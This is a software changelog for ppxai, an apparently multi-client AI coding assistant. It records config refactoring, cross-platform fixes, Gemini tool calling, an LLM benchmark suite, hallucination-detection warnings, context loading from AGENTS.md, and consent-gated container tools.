- **DAG-based config initialization** - Replaced `__getattr__` lazy loading with explicit `initialize()`
  - Module-level PROVIDERS/MODELS dicts populated at startup
  - In-place mutation (`.clear()` + `.update()`) ensures all references stay fresh
  - EngineClient uses `@property providers_config` instead of snapshot
  - Removed 4 workarounds (deferred imports, manual re-fetches)
  - Added `reset_config_after_test` fixture for test isolation
  - All 1157 tests pass (100% pass rate)
- **New `EngineClient.reload_config()` method** - Single entry point to refresh all cached config data
  - Refreshes ConfigStore + shell/agent configs
  - Automatically called by `/config reload` command

### Fixed - Platform Alignment (Windows/macOS/Linux)

- **Signal handling** - SIGINT (Ctrl+C) and SIGTERM now work on all platforms including Windows
  - Removed Windows exclusion for signal handlers
  - TUI gracefully shuts down on both signals across all platforms
  - Uses `call_from_thread()` for thread-safe quit action
- **Binary search path filtering** - Platform-aware filtering for efficiency
  - Windows skips `/usr/*` paths (Unix-only)
  - Unix/macOS/Linux skip `AppData` paths (Windows-only)
  - Desktop app uses filtered paths from config
- **Path expansion standardization** - Standardized to `Path.home()` for internal paths
  - Intentional `os.path.expanduser()` kept only in tool handlers (supports `~username` syntax)
  - Consistent path handling across all platforms

### Fixed - TUI EventBus Stability

- **WARNING event handler** - Added ENGINE_WARNING event handler for hallucination detection alerts
  - Displays validation warnings in chat with yellow ⚠ indicator
  - Completes v1.15.2 response validation system integration with TUI
  - Fixes "Unhandled event type: EventType.WARNING" debug messages
- **EventBus handler resilience** - Added NoMatches guards to all event handlers
  - Prevents crashes when handlers fire before chat_view is mounted
  - Fixes "No nodes match '#chat-view'" errors during startup/shutdown
  - Protected handlers: `_on_tool_call`, `_on_tool_result`, `_on_tool_error`, `_on_engine_error`, `_on_engine_warning`, `_on_engine_info`
- **Shell consent dialog threading** - Verified correct implementation using `call_from_thread()` + callback pattern
  - No `wait_for_dismiss` usage (follows Textual best practices)

### Fixed - Engine & Performance

- **Model hints debug noise** - Removed verbose "no model hints matched" messages
  - Only logs when hints ARE matched, not when they aren't
  - Reduces duplicate log messages during session restoration and model switching
  - Available patterns still visible via `/context show` command
- **Working directory change deduplication** - Only emit WORKING_DIR_CHANGED event when directory actually changes
  - Compares resolved paths to prevent duplicate events
  - Fixes double events from temporary cwd switches during tool execution

### Added - Benchmarks & Testing

- **DGX Spark benchmarks** - Added benchmark results for local models
  - GPT-OSS-120B, Qwen3-30B-A3B, Qwen2.5-Coder-32B tested
  - Results tracked in `benchmarks/llm-eval/results/`
  - Hallucination resistance gate tests added

### Documentation

- **installation.md** - Added platform-specific notes section
  - Clipboard support requirements per platform
  - Signal handling (Ctrl+C, SIGTERM) on all platforms (v1.15.3+)
  - Linux headless requirements (`xclip`/`xsel`)
- **MEMORY.md** - Added v1.15.3 critical patterns:
  - Pattern #8: TUI EventBus Handler Resilience
  - Pattern #9: WARNING Event Handling
  - Pattern #10: Working Directory Change Deduplication
- **RELEASE-NOTES-v1.15.3.md** - Complete release documentation with implementation details

---

## [1.15.2] - 2026-02-06

### Added - Gemini Native Tool Calling

- **Native function calling** - Gemini provider now uses `function_declarations` instead of prompt-based tool calling
  - Converts OpenAI tool format to Gemini format with `_convert_tools_to_gemini()`
  - Handles tool calls in streaming and non-streaming modes
  - Default capabilities include `native_tool_calling=True`
  - Backward compatible - prompt-based mode works with `native_tool_calling: false`
- **Gemini generation params** - Loads `temperature`, `top_p`, etc. from `ppxai-config.json`
- **Perplexity generation params** - Also loads generation params from config
- **Workaround for web search** - `web_search` tool now available for Gemini in agent mode
  - Uses premium search (Perplexity → Gemini grounding API → DuckDuckGo fallback)
  - Separate grounding-only API call when agent needs web data
- **Limitation:** Multi-tool use (GoogleSearch + function_declarations) requires Live API
  - Standard `generate_content` API cannot mix grounding with tools

### Added - LLM Benchmark Suite

- **Comprehensive benchmark suite** (`benchmarks/llm-eval/`) - 6 test categories, 21+ test cases
  - `hallucination_resistance` - Gate tests for basic reliability (must pass 100%)
  - `tool_calling` - Native tool execution accuracy
  - `file_editing` - apply_patch, replace_block, insert_text
  - `code_generation` - Generate working code from descriptions
  - `multi_step_tasks` - Complex multi-step agent workflows
  - `error_recovery` - Handle failures and retry
- **Generation params from config** - Benchmarks load `temperature`, `top_p` from `ppxai-config.json`
- **Engine runner** - Benchmark evaluation using ppxai Engine (not subprocess)
- **Test ordering** - `hallucination_resistance` runs first as gate tests

### Added - ppxaide TUI Improvements

- **Streaming cancellation** - Ctrl+C during streaming gracefully cancels the response
- **SIGINT handler** - Graceful shutdown on Ctrl+C for Linux/macOS
- **Trace logging mode** - `--trace` flag for verbose per-event logging (separate from `--debug`)
- **Performance optimization** - Network file crash fix (WinError 4350 on DFS paths)
- **StatusBar refactoring** - Extracted helpers (`_format_cwd_display`, `_update_checkpoint_badge`)

### Added - Response Validation & Hallucination Detection

- **ResponseValidator class** (`engine/tools/validator.py`) - Detects when LLM models:
  - Claim success after tool failures (e.g., "I've created the file" when write_file returned error)
  - Claim file operations without calling appropriate tools
  - Output tool call JSON as text instead of making actual calls
  - Fabricate output that looks like tool results (fake shell listings)
- **WARNING event type** - New SSE event for real-time validation warnings to clients
- **Web app warning display** - Styled warnings with severity, message, details, and suggested actions
- **Enhanced tool system prompt** - 5 new critical instructions for tool result validation:
  1. Always check tool results before claiming success
  2. Never claim file creation without tool confirmation
  3. Must call display_file when asked to display files
  4. Must use execute_shell_command for shell commands
  5. Call tools directly, never output JSON in response text

### Added - Terminal Features

- **`/terminal` command** - Shows terminal detection and image protocol config help
- **`PPXAI_TERMINAL` and `PPXAI_IMAGE_PROTOCOL`** - Environment variables for multi-terminal setups
- **Double Ctrl+C to quit** - Pattern in ppxaide prevents accidental exits

### Fixed - VSCode display_file Integration

- **EventBus architecture completion** - Fixed display_file tool in VSCode extension
  - Files now open in editor tab (ViewColumn.Beside) instead of chat window
  - Added missing `display_file` case in `httpClient.mapServerEvent()`
  - Completed incomplete EventBus refactoring - `handleStreamEvent()` now calls `processStreamEvent()`
  - Added `processDisplayFile()` in `stream.ts` and `stream:display_file` event type
  - Root cause: EventBus infrastructure existed but wasn't connected
- **Lesson learned:** Incomplete refactoring can leave both old and new code paths active

### Fixed - Unicode Whitespace & Tool Calling

- **Unicode whitespace normalization** in `apply_patch` - NBSP (`\xa0`), NNBSP (`\u202f`), Thin Space now match regular spaces
- **5-level fuzzy matching** in `_replace_hunk()`: exact → CRLF → Unicode normalize → strip+normalize → collapse
- **Truncated tool call detection** - Detects "I'll use X tool" with incomplete JSON and provides recovery feedback
- **GPT-OSS intermittent tool calling** - Auto-retry with targeted guidance when vLLM Harmony parser fails

### Fixed - Configuration & UI

- **Autocomplete** preserves command prefix for subcommands (`/provider ` + TAB works)
- **`/status`** shows terminal override indicators when env vars are set
- **Config loader** now includes all config sections (`server`, `session`, `tui`, `paths`, etc.)
- **`server.idle_timeout`** config now properly read (was always using 300s default)
- **Web app `/context reload`** shows correct message instead of false "not found"
- **Web app clipboard button** now uses correct global reference (`window.ppxai`)
- **Web app `display_file` event** now handled properly (opens split preview)

### Documentation

- Comprehensive terminal image display guide in installation.md
- GPT-OSS "explain before calling" tool issue and `max_tokens` mitigation

### Technical

- **Gemini provider:** `_convert_tools_to_gemini()`, `_parse_function_call()`, generation params support
- **Benchmark suite:** 20+ test cases across 6 categories, engine runner integration
- **StatusBar helpers:** `_format_cwd_display()`, `_update_checkpoint_badge()` extracted
- **EventBus logging:** Now tied to `--trace` mode instead of `--debug`
- **Network file handling:** OSError exception handling for DFS/network paths (WinError 4350)
- **Validation system:** `ValidationResult` enum, `ValidationWarning` dataclass, 27 new tests
- **Test coverage:** 20 new tests for Unicode normalization, 20 for truncation detection
- **Total tests:** 1,105 passing tests

---

## [1.15.1] - 2026-01-29

### Added - AI Tool Integration

- **`display_file` tool** - AI can now proactively show files after generating/modifying them
  - Works across all clients: ppxaide (Textual TUI), ppxai (Rich TUI), VSCode, Web
  - Reuses existing `/show` command infrastructure - no parallel event systems
  - INFO event with `execute_command` metadata triggers client-side `/show` command
  - Graceful degradation: clients without interception just show the INFO message

### Fixed - ppxaide TUI Performance

- **UI responsiveness during streaming** - Worker threads with `call_from_thread()` prevent event loop blocking
  - UI stays responsive during 30+ second HTTP waits
  - Scrolling, history navigation work during streaming
  - Footer status widget shows live elapsed timer
- **CPU usage fix** - Timer cleanup safeguard prevents runaway processes
- **VSCode extension cleanup** - Removed 10 unused imports from chatPanel.ts
- **Copy button layout** - Moved to bottom of message bubble (matches VSCode)

### Technical

- Textual's `call_from_thread()` for thread-safe UI updates from worker threads
- Worker threads with isolated asyncio event loops
- Footer status widget with 100ms timer updates
- Input box disabled during streaming to prevent concurrent requests
- INFO events with metadata for client-agnostic command execution

---

## [1.15.0] - 2026-01-26

### Added - New TUI Engine Integration

- **Complete TUI rewrite with engine integration** - Full async streaming, event-driven architecture
- **Real-time token/cost tracking** - Display usage stats with smart formatting (K/M suffixes)
- **Tool execution display** - Show AI tool calls, results, and errors in chat with proper formatting
- **Bootstrap context loading** - Auto-load AGENTS.md/CLAUDE.md on TUI startup
- **Context badge** - Status bar shows context scope (global/project/subdir)
- **Command factory pattern** - All 30 commands using centralized factory with type-based dispatch
- **7 validation scripts** - Comprehensive validation for all Phase 6 features
- **Performance optimization** - 3.5M command lookups/sec, 6.1M event processing/sec

### Added - TUI Commands

- **`/context` command** - Show context usage info (KeyValueResult)
- **`/context show`** - Display bootstrap hierarchy (TreeResult)
- **`/context hints`** - Show active provider/model hints (KeyValueResult)
- **`/context reload`** - Reload bootstrap from disk (ConfirmationResult)
- **`/usage` command** - Show usage statistics with multiple display modes
- **`/usage show|session|provider|off`** - Control usage display format

### Changed

- **Removed alias conflict** - `/test` command no longer uses "t" alias (reserved for `/tools`)
- **Event-driven messaging** - STREAM_START, STREAM_CHUNK, STREAM_END, TOOL_CALL, TOOL_RESULT, TOOL_ERROR
- **Smart truncation** - Tool arguments capped at 100 chars, results at 500 chars
- **Usage auto-update** - Token/cost stats refresh after each STREAM_END event

### Fixed

- **ErrorResult status parameter** - Fixed 4 missing `status=ResultStatus.ERROR` parameters in session commands
- **Mock fixtures** - Enhanced test mocks with proper return values for all engine methods
- **Test assertions** - Updated to accept all valid result types (ListResult, ConfirmationResult, etc.)

### Testing

- **28/28 unit tests passing** - Complete command factory test suite
- **7/7 integration tests passing** - End-to-end TUI validation
- **5 validation scripts** - Bootstrap, token/cost, tool display, commands, integration
- **Performance benchmarks** - Established baseline metrics for command/event processing

### Architecture

- **Phase 6.1** - Engine connection with async streaming
- **Phase 6.1.1** - Command factory integration (removed 434 lines of legacy code)
- **Phase 6.2** - Command handler validation (30 commands, 9 categories)
- **Phase 6.3** - Bootstrap context loading
- **Phase 6.4** - Token/cost tracking with smart formatting
- **Phase 6.5** - Tool execution display with TOOL_* events
- **Phase 6.6** - Integration testing & validation

### Documentation

- **PHASE-6-PROGRESS.md** - Comprehensive progress tracking
- **PHASE-7-POLISH-RELEASE.md** - Release preparation guide
- **Validation scripts** - scripts/validate_tui_*.py (5 scripts)

## [1.14.2] - 2026-01-23

### Added - Hierarchical Context Scopes

- **Global context** - Load defaults from `~/.ppxai/AGENTS.md` across all projects
- **Project context** - Load from `{git_root}/AGENTS.md` for project-specific instructions
- **Subdirectory context** - Load from `{cwd}/AGENTS.md` for directory-specific overrides
- **Scope merge strategy** - Files from all scopes merge additively (global → project → subdir)
- **`/context show` command** - Display bootstrap context hierarchy with scope labels
- **`GET /context/bootstrap` endpoint** - HTTP API for scoped bootstrap status

### Added - Enhanced Context Providers (merged from v1.14.3)

- **`@clipboard` provider** - Inject clipboard text content with `@clipboard` in messages
- **`@url` provider** - Fetch and inject web content with `@https://example.com/file.md`
- **Include directive** - Compose AGENTS.md from multiple files: `<!-- include: ./docs/style.md -->`
- **Hint templates** - Define reusable hint sets in `~/.ppxai/hint-templates.yaml`, reference with `- template: name`

### Changed

- **Gemini default model** - Changed from `gemini-2.0-flash` to `gemini-2.5-flash` (2.0 deprecated March 2026)
- **Provider/model hints merging** - Hints from all scopes are combined (not replaced)
- **`/context reload`** - Now reloads from all scope levels with improved feedback
- **Bootstrap status API** - Returns `sources` array with path, scope, and size for each file

### Architecture

- **`find_git_root()`** - New helper to detect git repository root for project scope
- **`ContextScope` enum** - Scope labels (global, project, subdir)
- **`find_bootstrap_files_by_scope()`** - Hierarchical scope discovery
- **`ScopedBootstrapSource` dataclass** - Bootstrap file metadata with scope info
- **`load_bootstrap_context_merged()`** - Scope-aware context loading with merge
- **`inject_clipboard_context()`** - Clipboard content injection
- **`inject_url_context()`** - URL content fetching with HTML-to-text conversion
- **`_process_includes()`** - Recursive include directive processing with cycle detection
- **`load_hint_templates()`** - Template loading from ~/.ppxai/hint-templates.yaml

### Dependencies

- **pyperclip>=1.8.0** - Cross-platform clipboard access for `@clipboard` provider

## [1.14.1] - 2026-01-21

### Added - Editor Command Support

- **`/edit` command for VSCode** - Opens file in native VSCode editor with proper language mode, supports `file:line:col` syntax
- **`/edit` command for Web App** - Monaco-style editor with syntax highlighting, line numbers, Ctrl+S save
- **`/context reload` command** - Refresh AGENTS.md/CLAUDE.md from disk without restarting session (TUI, VSCode, Web)
- **`POST /files/write` endpoint** - Server-side file write support for VSCode/Web editors
- **Auto-reload on save** - Editing AGENTS.md or CLAUDE.md automatically offers to reload bootstrap context

### Fixed

- **Gemini provider error formatting** - Added missing `_format_error` and `_log_error_traceback` methods to GeminiProvider class

### Cancelled

- **TUI `/edit` command** - Cancelled for Rich TUI; ppxaide (Textual TUI) provides full file editing via CodeEditor widget with syntax highlighting

## [1.14.0] - 2026-01-19

### Added - Bootstrap Context System

- **AGENTS.md/CLAUDE.md support** - Load project-specific instructions from bootstrap files on startup
- **YAML front matter** - Provider and model-specific hints in structured header
- **Dynamic prompt assembly** - System prompt rebuilds automatically when switching provider/model
- **`local` provider inheritance** - ollama, vllm, lmstudio providers inherit from `local` hints
- **Model pattern matching** - Glob-style patterns match model IDs (e.g., `deepseek-r1*`)
- **Configurable file aliases** - User-defined fallback list via `bootstrap.files` config
- **Bootstrap enable/disable** - Toggle via `bootstrap.enabled` config option

### Added - Context Hints Debugging

- **`/context hints` command** - Shows active provider/model hints for current session
- **`/status` hints display** - Shows count of active hints with inheritance indicator (e.g., `3+ provider hints`)
- **Debug logging on switch** - Logs hint transitions when provider/model changes (with `/debug-log on`)
- **`/context/hints` HTTP endpoint** - VSCode extension can query active hints

### Fixed

- **VSCode/Web table rendering** - Markdown tables now use word-wrap instead of horizontal scrollbars
- **CSS table-layout** - Changed from `display: block` with `overflow-x` to `table-layout: fixed` with `word-wrap`
- **Perplexity "messages must alternate" error** - Fixed session corruption when restoring tool-use sessions that start with assistant messages
- **HTTP server session autosave** - Server now calls `save_dirty()` after each chat response (was only saving usage stats)
- **Session alternation validation** - New `validate_and_fix_alternation()` method sanitizes sessions on load/save, removing leading assistant messages
- **Error rollback in chat_with_tools** - User message rollback now only happens on first iteration, preventing session corruption during multi-turn tool calls
- **Session logger routing** - Changed session.py logger from "tui" to "session" for proper server-debug.log output

### Architecture

- **`ppxai/engine/bootstrap.py`** - New module with `BootstrapContext` class for parsing and prompt assembly
- **`EngineClient._bootstrap_context`** - Stores parsed bootstrap context for session
- **`get_active_hints()` method** - Returns detailed breakdown of active hints
- **`get_active_hints_for()` method** - `BootstrapContext` method for provider/model-specific hint retrieval

## [1.13.10] - 2026-01-16

### Added - Web App Enhancements

- **Image preview in /show command** - Web app now displays PNG, JPG, GIF, WebP, SVG, BMP, ICO files directly in the preview panel
- **PDF preview in /show command** - Web app now displays PDF files using the browser's native PDF viewer
- **YAML/TOML/HCL parsing for /show** - Web app now supports structure-aware previews for YAML, TOML, and HCL/Terraform files
- **Loop detection for tool calls** - Configurable `max_same_tool_calls` (default: 3) prevents models from calling the same tool repeatedly. Forces synthesis after threshold is reached.

### Added - Architecture Improvements

- **Command Factory pattern** - Migrated all slash commands to factory pattern in `ppxai/commands/` package with self-registration
- **SessionManager singleton** - Thread-safe session management for HTTP server with proper async locks
- **ConfigStore pattern** - Thread-safe configuration with explicit `initialize()` at entry points
- **Config seeding on first run** - Bundled `ppxai-config.example.json` is copied to `~/.ppxai/` on first run
- **Constants module** - New `ppxai/constants.py` centralizes magic strings and default values
- **Improved provider error formatting** - User-friendly error messages for connection, auth, and rate limit errors

### Fixed

- **Tool parameter aliasing with duplicates** - Fixed issue where models send both canonical and alias names in same call (e.g., both `file_path` AND `filepath`). Now removes duplicate aliases instead of passing them to tool execution.
- **Session restore working directory** - Fixed issue where status bar showed wrong working directory after session restore. Now `set_working_dir()` updates both `context_injector.working_dir` and `session.working_dir`.
- **Session restore tools state** - Session now saves and restores `tools_enabled` state. Tools are automatically re-enabled when restoring a session that had tools enabled.
- **Message alternation on errors** - User message is now rolled back when provider returns error or user interrupts, preventing "messages must alternate" errors on retry.
- **Relative /cd path resolution** - `/cd` command now correctly resolves relative paths.
- **apply_patch tool** - Now handles delete+recreate pattern and detects no-change errors.
- **Loop detection argument checking** - Loop detection now checks tool arguments, not just tool names.

### Changed

- **Removed BUILTIN_PROVIDERS** - JSON config is now the single source of truth for provider definitions
- **Explicit config initialization** - Entry points must call `initialize()` before using config (no import-time side effects)
- **HTTP error handling** - Standardized on `HTTPException` exclusively, removed unused `JSONResponse`

### Technical Debt Addressed

- Extracted `SessionManager` from `http.py` (467 lines)
- Extracted `BaseConsentManager` reducing consent.py by 14%
- Refactored container tools to `CLITool` hierarchy reducing boilerplate by 40%
- Replaced dangerous `eval()` with AST-based safe evaluation in calculator
- Added selective logging to 22 silent error handling instances
- Documented DAG import structure in `architecture.md`
- Replaced `os._exit()` with graceful shutdown via `asyncio.Event` for proper cleanup
- Refactored `client.py` via 5-phase extraction (2,037→1,311 lines, 36% reduction)
- Refactored `chatPanel.ts` with EventBus + State Machine architecture (5,123→2,773 lines, 46% reduction)
- Created `handlers/` module with 1,658 lines of extracted handler code

## [1.13.9] - 2026-01-12

### Added - Session Persistence & Auto-Recovery

- **Session state file** - New `~/.ppxai/session-state.json` tracks session dirty/clean state for crash recovery
- **Command history persistence** - User input history is saved per session and restored on reload
- **Working directory persistence** - Session remembers the working directory set via `cd` command
- **Auto-save after each roundtrip** - Sessions are automatically saved after each chat exchange (configurable interval)
- **Auto-restore on startup** - Configurable behavior: `"always"`, `"prompt"` (default), or `"never"`
- **Crash recovery** - Dirty sessions (from crashes/force-quit) are automatically detected and recovered
- **Graceful exit handling** - Sessions marked clean on `/quit`, Ctrl-C (double), or EOF

### Added - Configuration

- **Session config section** - New `"session"` key in `ppxai-config.json`:
  ```json
  {
    "session": {
      "auto_restore": "prompt",
      "auto_save_interval": 1
    }
  }
  ```

- **Context limits config section** - New `"context"` key for configurable truncation and model limits:
  ```json
  {
    "context": {
      "max_injection_size": 100000,
      "default_context_limit": 128000,
      "warn_at_percent": 80
    }
  }
  ```

- **Per-model context_limit** - Models can specify their context window size:
  ```json
  {
    "providers": {
      "vllm-gpt-oss": {
        "models": {
          "openai/gpt-oss-120b": {
            "context_limit": 131072
          }
        }
      }
    }
  }
  ```

- **Context usage warning** - Shows warning when approaching context limit (configurable threshold)
- **Tools enable notification** - Shows context limit and truncation info when enabling tools
- **`/context` command** - Show context usage, injected files, and visual progress bar (TUI, Web, VSCode)
- **`/context clear` command** - Remove injected @file/@git/@tree content from history to free context space
- **Context badge in TUI** - Status line shows `Ctx: X%` with color coding (green <80%, yellow 80-99%, red ≥100%)
- **Context badge in VSCode** - Header shows context usage percentage with click-to-clear functionality

### Fixed

- **Shell `cd` command updates engine working directory** - When AI calls `execute_shell_command` with `cd`, it now updates `engine.set_working_dir()` instead of running a subprocess (which only changed the subprocess directory). Fixes `list_directory` showing wrong directory after AI-issued `cd` command.
- **@tree context truncation** - `@tree` injection now truncates at 100KB limit (same as `@file` and `@git`) to prevent "too many tokens" errors with large codebases
- **TUI @file autocomplete after cd** - File completion now uses engine's working directory instead of process cwd, so @filename autocomplete correctly shows files from the current directory after using cd command
- **TUI /show command after cd** - `/show @filename` and `/show filename` now search in the engine's working directory (set by cd) instead of the process cwd
- **Desktop app missing data viewers** - Added `components/` and `styles/` directories to `ppxai-desktop.spec` so data viewer CSS/JS files are bundled and deployed to `~/.ppxai/web/`
- **Tool parameter aliasing** - Added dynamic parameter normalization in ToolManager to handle model variations. Different tools use different naming conventions (`read_file` expects `filepath`, `apply_patch` expects `file_path`), and models may use either. The new `_normalize_params()` method maps model-provided names to what each tool expects. Comprehensive alias groups cover: file paths, directories, commands, queries, diffs, URLs, locations, containers, pods, text content, and search/replace operations.
- **Context overflow prevention** - Added token estimation in OpenAI-compatible provider to prevent "max_tokens must be at least 1" errors from vLLM when injected `@file` context exceeds model's 128K context window. Now shows a friendly error message suggesting to remove file references or start a new conversation instead of cryptic API error.
- **Empty responses after tool calls** - Fixed issue where some models (e.g., GPT-OSS 120B via vLLM) would execute tools correctly but return empty text responses instead of summarizing the results. Now detects empty responses after tool iterations and prompts the model for a summary.
- **Reasoning model support** - Handle models that return content in `reasoning_content` instead of `content` field
- **Hash-based context deduplication** - Injecting same content twice (e.g., `@git` with unchanged diff) no longer duplicates. Uses MD5 hash to detect identical content and skip re-injection.
- **Gemini model context limits** - Added `context_limit: 1000000` for all Gemini models in example and project configs (was falling back to 128K default)

## [1.13.8] - 2026-01-11

### Added - Data Visualization

- **CSV/TSV Table Viewer** - Interactive table display with sorting, pagination, and filtering
  - TUI: Rich tables with pagination controls (`n`/`p` for next/prev, `s` for source view)
  - Web: Interactive DataTableViewer component with column sorting and search
- **JSON/YAML Tree Viewer** - Collapsible tree view for structured data
  - TUI: Rich tree with expand/collapse controls
  - Web: Interactive DataTreeViewer with expand all/collapse all
- **Format Detection** - Auto-detect CSV, TSV, JSON, YAML, TOML, HCL from extension and content
- **View Toggle** - Switch between rendered (table/tree) and source (syntax-highlighted) views
  - TUI: `/show file.csv --source` flag or `s` key during viewing
  - Web: "Rendered | Source" toggle button in preview panel
- **TOML/HCL Support** - Parse and display TOML and HCL/Terraform files as trees

### Added - Container Management Tools

- **Docker/Podman Tools** - Container lifecycle management with consent for destructive operations
  - `container_list` - List containers (running or all)
  - `container_logs` - Get container logs with tail/since options
  - `container_inspect` - Detailed container information
  - `container_start/stop/restart` - State management (requires consent)
  - `container_exec` - Execute commands in containers (requires consent)
  - `image_list` - List container images
- **Kubernetes Tools** - Pod and deployment management
  - `pod_list` - List pods across namespaces
  - `pod_logs` - Get pod logs with container selection
  - `pod_describe` - Detailed pod information
  - `deployment_list` - List deployments
  - `service_list` - List services
  - `kubectl_apply` - Apply manifests (requires consent)
  - `pod_exec` - Execute in pods (requires consent)
  - `namespace_list` - List namespaces
- **Runtime Detection** - Auto-detect Docker, Podman, and kubectl availability
- **Note**: Container tools are new and may require additional testing - please report issues

### Added - Configuration Options

- **Visualization Config** - New `visualization` section in ppxai-config.json
  - `max_rows` - Limit rows loaded for large CSV files (default: 10000)
  - `page_size` - Rows per page in TUI view (default: 50)
  - `tree_depth` - Initial tree expansion depth (default: 3)
  - `auto_detect` - Enable content-based format detection
  - `csv_delimiter` - Force delimiter or use 'auto'
- **Container Config** - New `tools.container` section
  - `enabled` - Enable/disable container tools
  - `require_consent` - Require consent for destructive operations
  - `timeout` - Command execution timeout

### Added - Dependencies

- **Optional `data` extras** - `pip install ppxai[data]` for YAML/HCL parsing
  - `pyyaml>=6.0` - YAML file parsing
  - `python-hcl2>=4.3` - HCL/Terraform file parsing

### Added - Testing

- **E2E Playwright tests** - 55 browser tests for DataTableViewer and DataTreeViewer components
- **CI Playwright integration** - GitHub Actions runs E2E tests with Chromium

### Fixed

- **`@filename` autocomplete in Web App** - Now uses `/files/search` server endpoint for real file suggestions
- **`@filename` autocomplete in VSCode** - `@git` and `@tree` now appear in autocomplete suggestions
- **Autocomplete popup persistence** - Popup now hides when sending a message (fixed async race condition)
- **`@git` truncation** - Git diff content now properly truncates at 100KB limit (was only setting flag, not truncating)

---

## [1.13.7] - 2026-01-09

### Added - Hot Reload Configuration

- **`/config reload` command** - Reload config without restarting TUI
- **`POST /config/reload` endpoint** - Server-side config reload for web clients
- **VSCode `ppxai.reloadConfig` command** - Reload config from VSCode command palette
- **Web app "Reload Config" menu** - Reload config from web app settings menu

### Added - TUI Improvements

- **`/status` toggles that save** - `/status datetime|version|cwd` now toggles and persists to config
- **TUI icon** - New bold `>_` symbol for better taskbar visibility

### Fixed

- **`provider_id` error** - Fixed `'EngineClient' object has no attribute 'provider_id'`
- **`get_total_usage()` error** - Fixed `'SessionManager' object has no attribute 'get_total_usage'`
- **Private function** - Renamed `_find_config_file()` to public `find_config_file()`

---

## [1.13.6] - 2026-01-08

### Added - Server Lifecycle & Configuration

- **Server idle auto-shutdown** - Server automatically shuts down after configurable inactivity period (default 5 minutes)
- **`/shutdown` endpoint** - Graceful server shutdown via HTTP POST request
- **Activity tracking middleware** - Resets idle timer on every client request
- **Server config section** - New `server.idle_timeout` and `server.port` in JSON config

### Added - System Prompt Configuration

- **Global system prompt** - Configure `system_prompt` at config root level
- **Per-provider system prompts** - Override system prompt per provider (e.g., reduce GPT-OSS chattiness)
- **Prompt modes** - `system_prompt_mode`: "prepend" (default), "append", or "replace"

### Added - TUI Enhancements

- **Status bar badges** - Version, current working directory, and date/time in TUI status bar
- **`/status` command** - Show provider, model, tools status, and working directory
- **`/tools on|off` aliases** - Shorter aliases for `/tools enable|disable`

### Added - Shell Tool Configuration

- **Configurable interactive commands** - `tools.shell.interactive_commands` list in JSON config
- **Non-interactive with args** - `tools.shell.non_interactive_with_args` for commands like `ssh host command`
- **SSH fix** - `ssh r1lx uptime` now works (previously blocked as "interactive")

### Added - Web App Server Control

- **Server badge click** - Click server badge to stop server (with confirmation)
- **Circuit breaker reconnection** - Exponential backoff retry pattern for server connection

### Fixed

- **TUI crash** - Fixed `'EngineClient' object has no attribute 'working_dir'` error

---

## [1.13.5] - 2026-01-08

### Fixed - Critical: Session Isolation

- **Multi-client session isolation** - VSCode extension and Desktop Web App now have isolated sessions when connected to the same server
- **Session ID via HTTP header** - All clients send `X-Session-Id` header; server routes requests to isolated EngineClient instances
- **Per-session state** - Each session maintains its own: conversation history, working directory, provider/model, tool consent state
- **Session lifecycle** - Sessions auto-expire after 1 hour of inactivity; usage saved on cleanup
- **Backward compatibility** - Clients without session ID use shared `default_engine` (existing behavior)

### Added - Session Management

- **`/sessions/list` endpoint** - Monitor active sessions for debugging (GET /sessions/list)
- **Session ID in responses** - `/status`, `/chat`, `/context/working_dir` return session ID
- **VSCode extension** - Generates unique `vscode-{uuid}` session ID per extension instance
- **Desktop Web App** - Generates unique `webapp-{uuid}` session ID per browser tab (via sessionStorage)

### Technical Details

- **Server**: New `get_or_create_session()` function routes requests to per-session EngineClient
- **Consent handling**: Consent requests keyed by `(session_id, file_path)` for proper isolation
- **Request serialization**: Each session has its own asyncio.Lock for chat request ordering

---

## [1.13.4] - 2026-01-08

### Fixed - Error Handling & LLM Guidance

- **SSL certificate support** - Added `SSL_CERT_FILE` environment variable support for corporate proxy certificates in all providers
- **Standardized error logging** - All providers now include full traceback in error events for better debugging
- **Windows shell guidance** - Added explicit warning in `execute_shell_command` that bash heredocs (`<<EOF`), `$()`, and bash builtins don't work on Windows
- **Tool parameter emphasis** - `apply_patch` description now emphasizes REQUIRED parameters to prevent missing argument errors
- **Actionable error tips** - File-not-found errors now suggest appropriate tools (`insert_text`, `list_directory`, `read_file`)
- **Line number validation tips** - `delete_lines` invalid range errors now suggest using `read_file` to check file length first

### Removed - Cleanup

- **docs/archive/** - Removed 39 obsolete documentation files (13KB) - preserved at v1.13.3 tag

---

## [1.13.3] - 2026-01-07

### Fixed - Session Management

- **TUI `/sessions` command** - Fixed KeyError 'saved_at' crash when listing sessions
- **Session data alignment** - All UIs (TUI, Web App, VSCode) now show consistent session info with Created and Last Saved timestamps
- **Robust session display** - `display_sessions()` now uses `.get()` for graceful handling of missing fields

### Changed - UI Consistency

- **Sessions table format** - All three UIs now display sessions in a markdown table with: Session, Messages, Provider/Model, Created, Last Saved columns
- **SessionInfo dataclass** - Added `saved_at` field to `SessionInfo` in engine types
- **HTTP endpoint** - `/sessions` endpoint now includes `saved_at` in response

### Fixed - File Editing Tools

- **Working directory resolution** - `apply_patch`, `replace_block`, `insert_text`, `delete_lines` now resolve relative paths against the engine's working directory instead of the process working directory
- **Critical fix** - Previously, when using file editing tools with a relative path like `task_analysis.ipynb`, the file would be created in `~/.ppxai/bin/` (where ppxai-server runs) instead of the project directory shown in the UI

### Fixed - Build/Release

- **validate-release.py** - Fixed UTF-8 encoding for Windows compatibility

## [1.13.2] - 2026-01-05

### Fixed - Desktop Web App & VSCode Extension

#### Markdown Rendering
- **Fixed bullet lists** - Changed from Unicode bullet (â€¢) to markdown dash (-) for proper rendering
- **Fixed `/usage` tables** - Both VSCode extension and Web App now show usage breakdown in table format
- **Updated marked.js** - Upgraded Web App from v9.1.6 to v11.1.1 (matching VSCode extension)

#### Desktop Web App
- **Auto-detect server URL** - Web UI now uses `window.location.origin` instead of hardcoded port
- **Favicon** - Added proper favicon (same icon as VSCode extension)
- **Markdown preview** - File preview panel now renders `.md` files with full markdown support
- **Preview link clicks** - Clicking relative links in markdown preview opens files instead of 404

#### Shared Modules
- **Command parity** - New shared JS/TS modules ensure identical commands across TUI, VSCode, and Web App
- **Formatter parity** - Consistent markdown formatting for all command responses

### Fixed - Cross-Platform Compatibility (Windows)

#### Tests
- **Path handling** - Tests now use `tempfile.gettempdir()` instead of hardcoded `/tmp`
- **Filename references** - Tests use filename only, not full paths with platform-specific separators
- **Rich console** - Added `legacy_windows=False` for OSC 8 hyperlink tests

#### Configuration
- **PEP 735** - Migrated from `[tool.uv].dev-dependencies` to `[dependency-groups].dev`

